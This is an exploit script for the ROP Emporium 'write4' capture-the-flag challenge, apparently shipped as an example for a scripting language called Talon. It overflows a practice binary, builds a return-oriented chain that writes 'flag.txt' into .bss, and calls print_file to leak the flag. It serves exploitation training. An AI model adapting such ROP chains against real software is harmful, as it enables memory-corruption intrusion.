# write4 (ROP Emporium, x86-64) solved in Talon.
#
# There is no "/bin/cat flag.txt" string in this binary: print_file() takes a
# path, so the path has to be written into memory first. Two things make that
# possible without any string in the file:
#
#   - a write gadget:  mov qword ptr [r14], r15 ; ret
#   - a .bss address:  elf.bss() gives the start of the writable data
#
# "flag.txt" is turned into two little-endian words with ord() and shifted into
# place eight bytes at a time, then print_file is called with that address.
#
# Run from the repository root on Linux:
#   talon run examples/ctf/write4/solve.talon

let elf = Elf("./examples/ctf/write4/write4")
let gadgets = ROP("./examples/ctf/write4/write4")

let align = gadgets.find_gadget("ret")
let pop_rdi = gadgets.find_gadget("pop rdi; ret")
let pop_r14_r15 = gadgets.find_gadget("pop r14; pop r15; ret")
let write_qword = gadgets.find_gadget("mov qword ptr [r14], r15; ret")

# A writable address from the binary itself rather than a guessed one.
let target = elf.bss()

# "flag.txt" as two 32-bit words, low byte first.
let path = "flag.txt"
let low = 0
let high = 0
for i in 0..4
    low = low + (ord(path[i]) << (i * 8))
end
for i in 4..len(path)
    high = high + (ord(path[i]) << ((i - 4) * 8))
end

let payload = cyclic(40) + p64(align)
payload = payload + p64(pop_r14_r15) + p64(target) + p64(low) + p64(write_qword)
payload = payload + p64(pop_r14_r15) + p64(target + 4) + p64(high) + p64(write_qword)
payload = payload + p64(pop_rdi) + p64(target) + p64(elf.plt["print_file"])

let p = process("./write4", cwd: "./examples/ctf/write4")
recvuntil(p, b"> ")
sendline(p, payload)
print(str(recvuntil(p, b"}")))
